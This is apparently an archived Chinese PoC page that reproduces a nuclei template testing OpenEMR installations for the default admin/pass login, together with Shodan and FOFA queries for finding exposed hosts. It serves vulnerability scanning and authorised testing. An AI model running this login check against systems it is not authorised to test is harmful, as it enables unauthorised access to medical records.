---
title: 'openemr-default-login: OpenEMR - Default Admin Discovery'
cve: ''
severity: 高危
type: ''
vendor: open-emr
product: OpenEMR
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openemr/openemr-default-login.yaml
biupoc_url: https://poc.biu.life/ti/VtHq-MZnPOArVmTu5xf_TBrAoYybmEs1KGshtFZRMuI14ZMzRfmbO1uDPBSF9AuFPu7Z4ImC-OXAvlefRmkPJlHWAir1lZu9Iww
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/openemr/openemr-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openemr/openemr-default-login.yaml
- https://www.open-emr.org/wiki/index.php/Getting_Started
- https://www.open-emr.org/wiki/index.php/Getting_Started_6.1.0
---

# openemr-default-login: OpenEMR - Default Admin Discovery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VtHq-MZnPOArVmTu5xf_TBrAoYybmEs1KGshtFZRMuI14ZMzRfmbO1uDPBSF9AuFPu7Z4ImC-OXAvlefRmkPJlHWAir1lZu9Iww) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OpenEMR
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

OpenEMR default admin credentials were discovered.fofa: app="OpenEMR"shodan: http.html:"OpenEMR"

## PoC

```yaml
id: openemr-default-login

info:
  name: OpenEMR - Default Admin Discovery
  author: Geekby
  severity: high
  description: OpenEMR default admin credentials were discovered.
  reference:
    - https://github.com/openemr/openemr-devops/tree/master/docker/openemr/6.1.0/#openemr-official-docker-image
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:open-emr:openemr:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: http.html:"OpenEMR"
    fofa-query: app="OpenEMR"
    product: openemr
    vendor: open-emr
  tags: openemr,default-login,vuln

http:
  - raw:
      - |
        POST /interface/main/main_screen.php?auth=login&site=default HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        new_login_session_management=1&languageChoice=1&authUser={{user}}&clearPass={{pass}}&languageChoice=10

    attack: pitchfork
    payloads:
      user:
        - admin
      pass:
        - pass

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - "main.php?token_main="
          - "OpenEMR"
        condition: and

      - type: status
        status:
          - 302
# digest: 490a00463044022017c24a8f5f79a18eed9c4af68dda830388763419f6abb9e6d136a341ec43e7be02205f52560de896a51371eceefeb75b95be466d5ca529816a679f2ce1916a606d83:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_openemr-default-login-openemr-default-admin-discovery.yaml`](../../pocs/2025/2025_openemr-default-login-openemr-default-admin-discovery.yaml)


## 参考链接

- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/openemr/openemr-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openemr/openemr-default-login.yaml
- https://www.open-emr.org/wiki/index.php/Getting_Started
- https://www.open-emr.org/wiki/index.php/Getting_Started_6.1.0
